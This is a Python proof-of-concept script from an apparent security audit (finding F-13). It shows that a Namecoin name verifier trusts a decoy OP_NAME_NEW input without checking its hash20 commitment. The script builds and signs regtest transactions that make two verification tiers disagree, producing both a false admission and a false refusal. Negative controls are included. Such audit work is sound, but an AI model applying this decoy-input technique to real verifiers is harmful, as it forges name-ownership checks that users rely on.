#!/usr/bin/env python3
"""
PoC for F-13 (NEW-S2-01, Class I HIGH):
`nc_rpc_adapter.py:1708-1740` sets `firstupdate_self_funded` from the first
`OP_NAME_NEW` input whose `trailing_script_pubkey` matches the `OP_NAME_FIRSTUPDATE`
output WITHOUT checking `p_new["hash20"] == HASH160(rand || name)`, then immediately
`break`s at line 1740.

Demonstrates two-way Tier-1 vs Tier-2 `writer_verified` split-brain on the EXACT SAME
cryptographically signed, mined regtest SegWit `OP_NAME_FIRSTUPDATE` transactions:
  1. `mode=false_true`: `vin[0]` = decoy `OP_NAME_NEW(00*20, spk_user)` signed `SIGHASH_ALL` (0x01),
     `vin[1]` = REAL `OP_NAME_NEW(HASH160(rand||name), spk_reg)` signed `SIGHASH_ALL` (0x01).
     - Tier-1 (`ColdNamecoinObserver` + `resolve_name(require_writer=True)`):
       matches `vin[0]` -> sets `firstupdate_self_funded=True` -> **ADMITS (`err=None`)**!
     - Tier-2 (`verify_tier2_name_history_page(..., require_writer=True)`):
       enforces `hash20 == HASH160(rand||name)` (`seallink_ref.py:4559`), matches `vin[1]`
       (`spk_reg != spk_user`) -> `owner_authored=False` -> **REFUSES `NAME_WRITER_UNVERIFIED`**!
       (Supplying `tx_decoy` as `prevout_tx_hex` to Tier-2 refuses `TICKET_PROOF_INVALID`.)
  2. `mode=false_false`: `vin[0]` = decoy `OP_NAME_NEW(00*20, spk_user)` signed `SIGHASH_NONE` (0x02),
     `vin[1]` = REAL `OP_NAME_NEW(HASH160(rand||name), spk_user)` signed `SIGHASH_ALL` (0x01).
     - Tier-1 (`ColdNamecoinObserver` + `resolve_name(require_writer=True)`):
       matches `vin[0]`, sees `0x02 != 0x01`, `break`s -> `firstupdate_self_funded=False` ->
       **REFUSES `NAME_WRITER_UNVERIFIED`**!
     - Tier-2 (`verify_tier2_name_history_page(..., require_writer=True)`):
       matches `vin[1]` (`spk_user == spk_user`, `SIGHASH_ALL`) -> **ADMITS**!
  3. Negative controls (honest single-`OP_NAME_NEW` `FIRSTUPDATE`):
     - Self-funded (`spk_user`, `SIGHASH_ALL`): BOTH Tier-1 and Tier-2 ADMIT (`require_writer=True`).
     - Registrar-funded (`spk_reg`, `SIGHASH_ALL`): BOTH Tier-1 and Tier-2 REFUSE `NAME_WRITER_UNVERIFIED`.
"""
from __future__ import annotations

import hashlib
import struct
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[5]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import nc_rpc_adapter as nca
import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available(), "Draft 2020-12 jsonschema required"

GENESIS_RT = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"


def h32(s: str) -> str:
    return hashlib.sha256(s.encode()).hexdigest()


def der_u(v: int) -> bytes:
    b = v.to_bytes((v.bit_length() + 7) // 8 or 1, "big")
    if b[0] & 0x80:
        b = b"\x00" + b
    return b"\x02" + bytes([len(b)]) + b


def sign_ecdsa_der(z32: bytes, sk_b: bytes, sht: int = 0x01) -> bytes:
    d_i = int.from_bytes(sk_b, "big")
    k_i = int.from_bytes(sl.sha256(b"poc13-ecdsa:" + sk_b + z32 + bytes([sht])), "big") % (sl._N - 1) + 1
    r_pt = sl._point_mul(sl._G, k_i)
    rv = r_pt[0] % sl._N
    sv_i = (pow(k_i, sl._N - 2, sl._N) * (int.from_bytes(z32, "big") + rv * d_i)) % sl._N
    body = der_u(rv) + der_u(sv_i)
    return b"\x30" + bytes([len(body)]) + body + bytes([sht])


def build_raw_tx(ver: int, vins: list, vouts: list) -> bytes:
    has_w = any(w for *_, w in vins)
    out = bytearray(struct.pack("<I", ver))
    if has_w:
        out.extend(b"\x00\x01")
    out.extend(sl._encode_varint(len(vins)))
    for ptx_le, pv, ss_b, seq_i, _ in vins:
        out.extend(ptx_le + struct.pack("<I", pv) + sl._encode_varint(len(ss_b)) + ss_b + struct.pack("<I", seq_i))
    out.extend(sl._encode_varint(len(vouts)))
    for val_s, spk_b in vouts:
        out.extend(struct.pack("<Q", val_s) + sl._encode_varint(len(spk_b)) + spk_b)
    if has_w:
        for *_, w_i in vins:
            out.extend(sl._encode_varint(len(w_i)))
            for it_w in w_i:
                out.extend(sl._encode_varint(len(it_w)) + it_w)
    out.extend(struct.pack("<I", 0))
    return bytes(out)


def mine_rt_hdr(prev_hash_le: bytes, mr_le: bytes, ntime: int) -> bytes:
    target = sl.bits_to_target(0x207FFFFF)
    for nonce in range(100000):
        hdr = struct.pack("<I", 0x00010004) + prev_hash_le + mr_le + struct.pack("<III", ntime, 0x207FFFFF, nonce)
        if int.from_bytes(sl.dsha256(hdr), "little") <= target:
            return hdr
    raise RuntimeError("failed to mine")


def make_block(prev_hash_le: bytes, ntime: int, height: int, txs_parsed: list[dict]) -> dict:
    def mt(leaves: list[bytes]) -> tuple[bytes, list[list[str]]]:
        lvls = [list(leaves)]
        while len(lvls[-1]) > 1:
            cur = lvls[-1]
            if len(cur) % 2 == 1:
                cur = cur + [cur[-1]]
            lvls.append([sl.dsha256(cur[i] + cur[i + 1]) for i in range(0, len(cur), 2)])
        brs = []
        for idx in range(len(leaves)):
            br, pos = [], idx
            for lvl in lvls[:-1]:
                row = lvl + ([lvl[-1]] if len(lvl) % 2 == 1 else [])
                br.append(row[pos ^ 1][::-1].hex())
                pos >>= 1
            brs.append(br)
        return lvls[-1][0], brs

    w_res = b"\x00" * 32
    w_root, w_brs = mt([b"\x00" * 32] + [t["wtxid_le"] for t in txs_parsed])
    cb_raw = build_raw_tx(
        1,
        [(b"\x00" * 32, 0xFFFFFFFF, b"\x02" + struct.pack("<H", height), 0xFFFFFFFF, [w_res])],
        [(5000, b"\x6a\x24\xaa\x21\xa9\xed" + sl.dsha256(w_root + w_res))],
    )
    cb_t = sl.parse_raw_tx(cb_raw)
    t_root, t_brs = mt([cb_t["txid_le"]] + [t["txid_le"] for t in txs_parsed])
    hdr = mine_rt_hdr(prev_hash_le, t_root, ntime)
    bh_le = sl.dsha256(hdr)
    return {
        "height": height,
        "header_hex": hdr.hex(),
        "block_hash_le": bh_le,
        "block_hash": bh_le[::-1].hex(),
        "cb_raw": cb_raw,
        "cb_br": t_brs[0],
        "w_cb_br": w_brs[0],
        "t_brs": t_brs,
        "w_brs": w_brs,
    }


def parsed_tx_to_rpc(tx_p: dict, blockhash: str, confirmations: int) -> dict:
    return {
        "txid": tx_p["txid"],
        "blockhash": blockhash,
        "confirmations": confirmations,
        "version": tx_p["version"],
        "vin": [
            {
                "txid": vin["prev_txid"],
                "vout": vin["prev_vout"],
                "scriptSig": {"hex": vin["script_sig"].hex()},
                "txinwitness": [w.hex() for w in vin["witness"]],
            }
            for vin in tx_p["vin"]
        ],
        "vout": [
            {
                "n": vo["n"],
                "value_sat": vo["value_sat"],
                "scriptPubKey": {"hex": vo["script_pubkey"].hex()},
            }
            for vo in tx_p["vout"]
        ],
    }


def main() -> None:
    sk_user = sl.deterministic_privkey("poc13-user")
    pk_user = sl.compressed_pubkey(sk_user)
    pol_user = {"kind": "key", "pk": pk_user}
    spk_user, _ = sl.compile_script_policy(pol_user)
    sc_user = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(pk_user)) + b"\x88\xac"

    sk_reg = sl.deterministic_privkey("poc13-reg")
    pk_reg = sl.compressed_pubkey(sk_reg)
    pol_reg = {"kind": "key", "pk": pk_reg}
    spk_reg, _ = sl.compile_script_policy(pol_reg)
    sc_reg = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(pk_reg)) + b"\x88\xac"

    nm_str = "id/dualnew"
    nm_b = nm_str.encode("utf-8")
    rand_b = b"\x13" * 20
    real_h20 = sl.hash160(rand_b + nm_b)
    decoy_h20 = b"\x00" * 20

    t0 = 1750000000
    b10_h = mine_rt_hdr(b"\x00" * 32, b"\x33" * 32, t0)
    b10_le = sl.dsha256(b10_h)
    tc10 = {
        "height": 10,
        "block_hash": b10_le[::-1].hex(),
        "nbits_hex": "207fffff",
        "epoch_start_time": t0,
        "recent_11_times": [t0 - 10 + i for i in range(11)],
    }

    v_rt = sv.Tier1Verifier(pinned_network="regtest", pinned_genesis=GENESIS_RT, operator_min_depth=1, enabled_modules=sv.ALL_OPTIONAL_MODULES)

    def run_case(label: str, *, include_decoy: bool, decoy_sht: int, real_is_user: bool) -> dict:
        fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", spk_user, name=nm_b, rand=rand_b, value=b"")
        vouts = [(1000, fu_spk)]

        real_spk = spk_user if real_is_user else spk_reg
        real_sk = sk_user if real_is_user else sk_reg
        real_pk = pk_user if real_is_user else pk_reg
        real_sc = sc_user if real_is_user else sc_reg

        tx_real_raw = build_raw_tx(
            0x7100,
            [(sl.sha256(f"real-src-{label}".encode()), 0, b"", 0xFFFFFFFF, [])],
            [(1000, sl.encode_name_output("NAME_NEW", real_spk, hash20=real_h20))],
        )
        tx_real = sl.parse_raw_tx(tx_real_raw)

        tx_decoy_raw = None
        tx_decoy = None
        if include_decoy:
            tx_decoy_raw = build_raw_tx(
                0x7100,
                [(sl.sha256(f"decoy-src-{label}".encode()), 0, b"", 0xFFFFFFFF, [])],
                [(1000, sl.encode_name_output("NAME_NEW", spk_user, hash20=decoy_h20))],
            )
            tx_decoy = sl.parse_raw_tx(tx_decoy_raw)
            uns = sl.parse_raw_tx(build_raw_tx(
                0x7100,
                [
                    (tx_decoy["txid_le"], 0, b"", 0xFFFFFFFF, []),
                    (tx_real["txid_le"], 0, b"", 0xFFFFFFFF, []),
                ],
                vouts,
            ))
            sig0 = sign_ecdsa_der(sl.compute_bip143_sighash(uns, 0, sc_user, 1000, decoy_sht), sk_user, sht=decoy_sht)
            sig1 = sign_ecdsa_der(sl.compute_bip143_sighash(uns, 1, real_sc, 1000, 0x01), real_sk, sht=0x01)
            tx_fu_raw = build_raw_tx(
                0x7100,
                [
                    (tx_decoy["txid_le"], 0, b"", 0xFFFFFFFF, [sig0, bytes.fromhex(pk_user)]),
                    (tx_real["txid_le"], 0, b"", 0xFFFFFFFF, [sig1, bytes.fromhex(real_pk)]),
                ],
                vouts,
            )
        else:
            uns = sl.parse_raw_tx(build_raw_tx(0x7100, [(tx_real["txid_le"], 0, b"", 0xFFFFFFFF, [])], vouts))
            sig0 = sign_ecdsa_der(sl.compute_bip143_sighash(uns, 0, real_sc, 1000, 0x01), real_sk, sht=0x01)
            tx_fu_raw = build_raw_tx(
                0x7100,
                [(tx_real["txid_le"], 0, b"", 0xFFFFFFFF, [sig0, bytes.fromhex(real_pk)])],
                vouts,
            )
        tx_fu = sl.parse_raw_tx(tx_fu_raw)
        blk11 = make_block(b10_le, t0 + 10, 11, [tx_fu])
        blk12 = make_block(blk11["block_hash_le"], t0 + 20, 12, [])

        # --- Tier-1 via unmodified ColdNamecoinObserver + resolve_name(require_writer=True) ---
        b_hashes = {h: h32(f"{label}-b{h}") for h in range(0, 13)}
        b_hashes[0] = GENESIS_RT
        b_hashes[10] = tc10["block_hash"]
        b_hashes[11] = blk11["block_hash"]
        b_hashes[12] = blk12["block_hash"]

        rpc_txs = {
            tx_real["txid"]: parsed_tx_to_rpc(tx_real, b_hashes[3], 10),
            tx_fu["txid"]: parsed_tx_to_rpc(tx_fu, b_hashes[11], 2),
        }
        if tx_decoy is not None:
            rpc_txs[tx_decoy["txid"]] = parsed_tx_to_rpc(tx_decoy, b_hashes[2], 11)

        def _rpc(method: str, *args):
            if method == "getblockchaininfo":
                return {
                    "chain": "regtest", "blocks": 12, "headers": 12,
                    "bestblockhash": b_hashes[12], "initialblockdownload": False, "mediantime": t0 + 15,
                }
            if method == "getindexinfo":
                return {"txindex": {"synced": True, "best_block_height": 12}}
            if method == "getblockhash":
                return b_hashes[int(args[0])]
            if method == "getblockheader":
                bh = args[0]
                h = next(k for k, v in b_hashes.items() if v == bh)
                return {"height": h, "hash": bh, "confirmations": 12 - h + 1, "time": t0 + (h - 10) * 10, "mediantime": t0 + (h - 10) * 10 - 5}
            if method == "getrawmempool":
                return []
            if method == "name_history":
                return [{"txid": tx_fu["txid"], "vout": 0, "height": 11}]
            if method == "getrawtransaction":
                tid = args[0]
                if tid in rpc_txs:
                    return rpc_txs[tid]
                raise RuntimeError("error code: -5")
            raise RuntimeError(f"unexpected {method} {args}")

        obs = nca.ColdNamecoinObserver(
            _rpc, [("p1", _rpc)], network="regtest", allow_local_clock_for_testing=True, clock_now_fn=lambda: t0 + 30
        )
        cv = obs.build_chain_view(extra_names=[nm_str], extra_policies=[pol_user])
        u0_t1 = cv["names"][nm_str]["updates"][0]
        _, err_t1 = v_rt.resolve_name(nm_str, sv.ChainView(cv), expected_owner_policy=pol_user, require_writer=True)

        # --- Tier-2 on the EXACT SAME tx_fu & blk11 with prevout_tx_hex = tx_real_raw ---
        def mk_t2_page(prev_raw: bytes) -> dict:
            return {
                "type": "seallink-tier2-name-history/1",
                "network": "regtest",
                "genesis": GENESIS_RT,
                "name": nm_str,
                "registration": {"txid": tx_fu["txid"], "vout": 0},
                "limit": 10,
                "has_more": False,
                "headers": [
                    {"height": 10, "header_hex": b10_h.hex()},
                    {"height": 11, "header_hex": blk11["header_hex"]},
                ],
                "updates": [{
                    "block_height": 11,
                    "block_hash": blk11["block_hash"],
                    "block_header_hex": blk11["header_hex"],
                    "tx_index": 1,
                    "tx_hex": tx_fu_raw.hex(),
                    "prevout_tx_hex": prev_raw.hex(),
                    "coinbase_tx_hex": blk11["cb_raw"].hex(),
                    "coinbase_merkle_branch": blk11["cb_br"],
                    "txid_branch": blk11["t_brs"][1],
                    "wtxid_branch": blk11["w_brs"][1],
                    "wtxid_coinbase_branch": blk11["w_cb_br"],
                }],
            }

        r_t2_real = v_rt.verify_tier2_name_history_page(
            mk_t2_page(tx_real_raw), pol_user, trusted_checkpoint=tc10, current_time=t0 + 30, require_writer=True
        )
        r_t2_decoy = None
        if tx_decoy_raw is not None:
            r_t2_decoy = v_rt.verify_tier2_name_history_page(
                mk_t2_page(tx_decoy_raw), pol_user, trusted_checkpoint=tc10, current_time=t0 + 30, require_writer=True
            )

        return {
            "t1_self_funded": u0_t1["firstupdate_self_funded"],
            "t1_verdict": "ADMIT" if err_t1 is None else f"REFUSE:{err_t1}",
            "t2_verdict": r_t2_real.verdict if r_t2_real.refusal_code is None else f"{r_t2_real.verdict}:{r_t2_real.refusal_code}",
            "t2_decoy_verdict": None if r_t2_decoy is None else f"{r_t2_decoy.verdict}:{r_t2_decoy.refusal_code}",
        }

    # EXPLOIT 1: mode=false_true -> Tier-1 ADMITS (false positive), Tier-2 REFUSES NAME_WRITER_UNVERIFIED!
    res_ft = run_case("false_true", include_decoy=True, decoy_sht=0x01, real_is_user=False)
    print(f"[EXPLOIT mode=false_true]  {res_ft}")
    assert res_ft["t1_self_funded"] is True
    assert res_ft["t1_verdict"] == "ADMIT"
    assert res_ft["t2_verdict"] == "REFUSE:NAME_WRITER_UNVERIFIED"
    assert res_ft["t2_decoy_verdict"] == "REFUSE:TICKET_PROOF_INVALID"

    # EXPLOIT 2: mode=false_false -> Tier-1 REFUSES NAME_WRITER_UNVERIFIED (false negative), Tier-2 ADMITS!
    res_ff = run_case("false_false", include_decoy=True, decoy_sht=0x02, real_is_user=True)
    print(f"[EXPLOIT mode=false_false] {res_ff}")
    assert res_ff["t1_self_funded"] is False
    assert res_ff["t1_verdict"] == "REFUSE:NAME_WRITER_UNVERIFIED"
    assert res_ff["t2_verdict"] == "ADMIT"
    assert res_ff["t2_decoy_verdict"] == "REFUSE:TICKET_PROOF_INVALID"

    # NEGATIVE CONTROL 1: honest single OP_NAME_NEW self-funded -> BOTH Tier-1 and Tier-2 ADMIT!
    res_neg_self = run_case("honest_self", include_decoy=False, decoy_sht=0x01, real_is_user=True)
    print(f"[NEG-CTRL honest_self]     {res_neg_self}")
    assert res_neg_self["t1_self_funded"] is True
    assert res_neg_self["t1_verdict"] == "ADMIT"
    assert res_neg_self["t2_verdict"] == "ADMIT"

    # NEGATIVE CONTROL 2: honest single OP_NAME_NEW registrar-funded -> BOTH Tier-1 and Tier-2 REFUSE!
    res_neg_reg = run_case("honest_reg", include_decoy=False, decoy_sht=0x01, real_is_user=False)
    print(f"[NEG-CTRL honest_reg]      {res_neg_reg}")
    assert res_neg_reg["t1_self_funded"] is False
    assert res_neg_reg["t1_verdict"] == "REFUSE:NAME_WRITER_UNVERIFIED"
    assert res_neg_reg["t2_verdict"] == "REFUSE:NAME_WRITER_UNVERIFIED"

    print("PASS: poc_13_adapter_name_new_hash20_splitbrain")


if __name__ == "__main__":
    main()
